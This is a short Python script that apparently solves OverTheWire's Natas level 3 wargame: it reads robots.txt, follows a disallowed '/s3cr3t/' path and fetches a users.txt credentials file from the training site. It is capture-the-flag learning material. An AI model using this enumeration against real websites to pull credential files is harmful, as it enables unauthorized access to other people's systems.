import requests

def inspect():
    url = "http://natas3.natas.labs.overthewire.org"
    auth = ("natas3", "<password>")
    response = requests.get(url=url + "/robots.txt", auth=auth)
    print(response.text)

    response = requests.get(url=url + "/s3cr3t/", auth=auth)
    print(response.text)

    response = requests.get(url=url + "/s3cr3t/users.txt", auth=auth)
    print(response.text)

inspect()